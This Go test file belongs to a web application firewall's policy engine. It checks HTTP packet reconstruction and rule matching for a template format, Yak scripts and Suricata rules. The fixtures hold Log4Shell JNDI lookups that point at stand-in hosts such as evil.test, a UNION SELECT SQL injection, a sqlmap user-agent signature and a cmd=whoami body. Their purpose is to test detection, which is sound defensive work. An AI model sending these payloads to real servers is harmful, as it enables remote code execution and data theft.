package policy

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestRawHTTPPacketReconstructionAndRoundTrip(t *testing.T) {
	req := httptest.NewRequest(http.MethodPost, "http://shop.example.test:8443/api/order?item=book&qty=2", strings.NewReader(`{"id":7}`))
	req.Host = "shop.example.test:8443"
	req.Proto = "HTTP/2.0"
	req.Header.Set("User-Agent", "Mozilla/5.0 FirebreakTest")
	req.Header.Set("Content-Type", "application/json")
	req.Header.Add("Cookie", "sid=abc")
	req.Header.Add("Cookie", "theme=dark")
	req.Header.Set("X-Custom-Token", "tok-99")
	req.Header.Set("Content-Length", "9999") // stale wire length should be replaced by actual inspection body length
	req.Header.Set("X-Firebreak-Real-IP", "198.51.100.42")
	req.Header.Set("X-Firebreak-Entry", "https:443")

	sample := SampleFromHTTPRequest(req, "198.51.100.42", []byte(`{"id":7,"expanded":"true"}`))
	if sample.Host != "shop.example.test" || sample.Proto != "HTTP/1.1" || sample.QueryString() != "item=book&qty=2" {
		t.Fatalf("unexpected sample metadata: %+v", sample)
	}
	if sample.UserAgent() != "Mozilla/5.0 FirebreakTest" || sample.Cookie() != "sid=abc; theme=dark" || sample.Header("x-custom-token") != "tok-99" {
		t.Fatalf("header accessors failed: ua=%q cookie=%q custom=%q", sample.UserAgent(), sample.Cookie(), sample.Header("x-custom-token"))
	}

	raw, err := sample.RawHTTPPacket()
	if err != nil {
		t.Fatal(err)
	}
	wire := string(raw)
	if !strings.HasPrefix(wire, "POST /api/order?item=book&qty=2 HTTP/1.1\r\nHost: shop.example.test:8443\r\n") {
		t.Fatalf("unexpected request line/host: %q", wire)
	}
	if strings.Contains(wire, "X-Firebreak-Real-IP") || strings.Contains(wire, "X-Firebreak-Entry") {
		t.Fatalf("internal Firebreak hop headers leaked into reconstructed packet: %q", wire)
	}
	if !strings.Contains(wire, "Content-Length: 26\r\n") {
		t.Fatalf("Content-Length did not reflect actual body length: %q", wire)
	}

	parsed, err := ParseRawHTTPPacket(raw)
	if err != nil {
		t.Fatal(err)
	}
	if parsed.Method != "POST" || parsed.Host != "shop.example.test" || parsed.Path != "/api/order?item=book&qty=2" || parsed.Body != `{"id":7,"expanded":"true"}` {
		t.Fatalf("round-trip parsed mismatch: %+v", parsed)
	}
	if parsed.Header("X-Custom-Token") != "tok-99" || parsed.UserAgent() != "Mozilla/5.0 FirebreakTest" {
		t.Fatalf("round-trip headers lost: %+v", parsed.Headers)
	}
}

func TestFireTplExtendedFieldsAndRegex(t *testing.T) {
	cases := []struct {
		name   string
		source string
		sample Sample
		want   bool
	}{
		{
			name: "user-agent regex",
			source: `schema: firebreak-tpl/v1
id: test-ua-regex
meta:
  name: ua-regex
  severity: high
request:
  matchers-condition: and
  matchers:
    - type: regex
      part: user_agent
      regex: ["sqlmap/[0-9]+\\.[0-9]+"]
mitigation:
  action: block
  mode: enforce`,
			sample: Sample{Method: "GET", Host: "a.test", Path: "/", Headers: map[string][]string{"User-Agent": {"sqlmap/1.7.2"}}},
			want:   true,
		},
		{
			name: "named header equals",
			source: `schema: firebreak-tpl/v1
id: test-named-header
meta:
  name: named-header
  severity: high
request:
  matchers-condition: and
  matchers:
    - type: regex
      part: header
      regex: ["(?m)^X-Api-Key:\\s*leaked-key\\r?$"]
mitigation:
  action: block
  mode: enforce`,
			sample: Sample{Method: "GET", Host: "a.test", Path: "/", Headers: map[string][]string{"X-Api-Key": {"leaked-key"}}},
			want:   true,
		},
		{
			name: "cookie suffix",
			source: `schema: firebreak-tpl/v1
id: test-cookie-suffix
meta:
  name: cookie-suffix
  severity: high
request:
  matchers-condition: and
  matchers:
    - type: regex
      part: cookie
      regex: ["role=admin$"]
mitigation:
  action: block
  mode: enforce`,
			sample: Sample{Method: "GET", Host: "a.test", Path: "/", Headers: map[string][]string{"Cookie": {"sid=1; role=admin"}}},
			want:   true,
		},
		{
			name: "raw reconstructed packet regex",
			source: `schema: firebreak-tpl/v1
id: test-raw-regex
meta:
  name: raw-regex
  severity: high
request:
  matchers-condition: and
  matchers:
    - type: regex
      part: raw
      regex: ["(?s)POST /login HTTP/1\\.1.*X-Trace: exploit-9"]
mitigation:
  action: block
  mode: enforce`,
			sample: Sample{Method: "POST", Host: "a.test", Path: "/login", Headers: map[string][]string{"X-Trace": {"exploit-9"}}, Body: "u=a"},
			want:   true,
		},
		{
			name: "non-matching referer",
			source: `schema: firebreak-tpl/v1
id: test-referer-miss
meta:
  name: referer-miss
  severity: high
request:
  matchers-condition: and
  matchers:
    - type: word
      part: referer
      words: ["evil.test"]
mitigation:
  action: block
  mode: enforce`,
			sample: Sample{Method: "GET", Host: "a.test", Path: "/", Headers: map[string][]string{"Referer": {"https://good.test/"}}},
			want:   false,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			d := BuildPathFireTpl("ext-test", "Extended Fields Test", "/", false, "block")
			d.Source = tc.source
			fn, err := Compile(d)
			if err != nil {
				t.Fatalf("compile failed: %v", err)
			}
			got, err := fn(tc.sample)
			if err != nil || got != tc.want {
				t.Fatalf("got=%v err=%v want=%v", got, err, tc.want)
			}
		})
	}
}

func TestYakExtendedHeaderRegexAndRawPacket(t *testing.T) {
	d := BuildPathFireTpl("yak-ext", "Yak Extended", "/", false, "block")
	d.Engine = "yak"
	d.Source = `match = func(req) {
		return (str.MatchRegex(req.user_agent, "(?i)jndi:(ldap|rmi)://") || str.Contains(http.Header(req, "X-Api-Version"), "${jndi:")) && !str.HasPrefix(req.path, "/healthz")
	}`
	fn, err := Compile(d)
	if err != nil {
		t.Fatal(err)
	}
	hitUA := Sample{Method: "GET", Host: "app.test", Path: "/login", Headers: map[string][]string{"User-Agent": {"${jndi:ldap://evil.test/a}"}}}
	if ok, err := fn(hitUA); err != nil || !ok {
		t.Fatalf("expected UA Log4Shell match, ok=%v err=%v", ok, err)
	}
	hitHeader := Sample{Method: "GET", Host: "app.test", Path: "/api", Headers: map[string][]string{"X-Api-Version": {"${jndi:dns://x}"}}}
	if ok, err := fn(hitHeader); err != nil || !ok {
		t.Fatalf("expected custom header match, ok=%v err=%v", ok, err)
	}
	bypassHealth := Sample{Method: "GET", Host: "app.test", Path: "/healthz", Headers: map[string][]string{"User-Agent": {"${jndi:ldap://evil.test/a}"}}}
	if ok, err := fn(bypassHealth); err != nil || ok {
		t.Fatalf("expected negated /healthz to skip, ok=%v err=%v", ok, err)
	}

	// Raw HTTP packet inspection inside Yak.
	dRaw := d
	dRaw.Source = `match = func(req) { return str.Contains(http.RawPacket(req), "X-Exploit: 1") && str.HasSuffix(req.path, ".php") }`
	fnRaw, err := Compile(dRaw)
	if err != nil {
		t.Fatal(err)
	}
	if ok, err := fnRaw(Sample{Method: "GET", Host: "app.test", Path: "/shell.php", Headers: map[string][]string{"X-Exploit": {"1"}}}); err != nil || !ok {
		t.Fatalf("expected Yak RawPacket match, ok=%v err=%v", ok, err)
	}
}

func TestSuricataReconstructedHTTPPacketBuffersAndPCRE(t *testing.T) {
	base := BuildPathFireTpl("suri-base", "Suricata Base", "/", false, "block")
	base.Engine = "suricata"

	tests := []struct {
		name   string
		source string
		hit    Sample
		miss   Sample
	}{
		{
			name:   "http.user_agent Log4Shell",
			source: `alert http any any -> any any (msg:"Log4Shell UA"; flow:established,to_server; http.user_agent; content:"${jndi:"; nocase; sid:2000001; rev:1;)`,
			hit:    Sample{Method: "GET", Host: "app.test", Path: "/", Headers: map[string][]string{"User-Agent": {"Mozilla ${JNDI:ldap://1.2.3.4/x}"}}},
			miss:   Sample{Method: "GET", Host: "app.test", Path: "/", Headers: map[string][]string{"User-Agent": {"Mozilla/5.0"}}},
		},
		{
			name:   "http.cookie and http.header",
			source: `alert http any any -> any any (msg:"Admin cookie hijack"; http.cookie; content:"role=superadmin"; http.header; content:"X-Debug-Bypass: true"; nocase; sid:2000002; rev:1;)`,
			hit:    Sample{Method: "GET", Host: "app.test", Path: "/dash", Headers: map[string][]string{"Cookie": {"sid=1; role=superadmin"}, "X-Debug-Bypass": {"TRUE"}}},
			miss:   Sample{Method: "GET", Host: "app.test", Path: "/dash", Headers: map[string][]string{"Cookie": {"sid=1; role=superadmin"}}},
		},
		{
			name:   "pcre with semicolon and alert tcp HTTP buffers",
			source: `alert tcp any any -> any any (msg:"ET-style PCRE SQLi"; flow:established,to_server; http.uri; pcre:"/union[\s\/\*]+select/i"; sid:2000003; rev:1;)`,
			hit:    Sample{Method: "GET", Host: "app.test", Path: "/items?id=1+UNION/**/SELECT+1"},
			miss:   Sample{Method: "GET", Host: "app.test", Path: "/items?id=1"},
		},
		{
			name:   "http.referer and http.content_type",
			source: `alert http any any -> any any (msg:"Suspicious xml post"; http.method; content:"POST"; http.content_type; content:"application/xml"; http.referer; content:"evil.test"; sid:2000004; rev:1;)`,
			hit:    Sample{Method: "POST", Host: "app.test", Path: "/rpc", Headers: map[string][]string{"Content-Type": {"application/xml; charset=utf-8"}, "Referer": {"https://evil.test/p"}}, Body: "<x/>"},
			miss:   Sample{Method: "POST", Host: "app.test", Path: "/rpc", Headers: map[string][]string{"Content-Type": {"application/json"}, "Referer": {"https://evil.test/p"}}, Body: "{}"},
		},
		{
			name:   "source CIDR matching with real client IP",
			source: `alert http 198.51.100.0/24 any -> any any (msg:"CIDR block"; http.uri; content:"/internal"; startswith; sid:2000005; rev:1;)`,
			hit:    Sample{IP: "198.51.100.77", Method: "GET", Host: "app.test", Path: "/internal/metrics"},
			miss:   Sample{IP: "203.0.113.5", Method: "GET", Host: "app.test", Path: "/internal/metrics"},
		},
		{
			name:   "raw HTTP packet input directly",
			source: `alert http any any -> any any (msg:"Raw packet match"; http.header; content:"X-Raw-Probe: yes"; http.request_body; content:"cmd=whoami"; sid:2000006; rev:1;)`,
			hit:    Sample{RawRequest: "POST /exec HTTP/1.1\r\nHost: app.test\r\nX-Raw-Probe: yes\r\nContent-Length: 10\r\n\r\ncmd=whoami"},
			miss:   Sample{RawRequest: "POST /exec HTTP/1.1\r\nHost: app.test\r\nContent-Length: 4\r\n\r\nping"},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			d := base
			d.Source = tc.source
			fn, err := Compile(d)
			if err != nil {
				t.Fatalf("compile failed: %v", err)
			}
			if ok, err := fn(tc.hit); err != nil || !ok {
				t.Fatalf("expected hit, ok=%v err=%v", ok, err)
			}
			if ok, err := fn(tc.miss); err != nil || ok {
				t.Fatalf("expected miss, ok=%v err=%v", ok, err)
			}
		})
	}

	// Response-only buffers and unsupported flow directions must stay rejected fail-closed.
	for _, bad := range []string{
		`alert http any any -> any any (msg:"resp"; flow:established,to_client; http.uri; content:"/"; sid:1; rev:1;)`,
		`alert http any any -> any any (msg:"resp buf"; http.stat_code; content:"500"; sid:2; rev:1;)`,
		`alert tcp any any -> any any (msg:"non-http tcp"; content:"SSH-2.0"; sid:3; rev:1;)`,
	} {
		d := base
		d.Source = bad
		if _, err := Compile(d); err == nil {
			t.Fatalf("unsupported rule accepted: %s", bad)
		}
	}
}
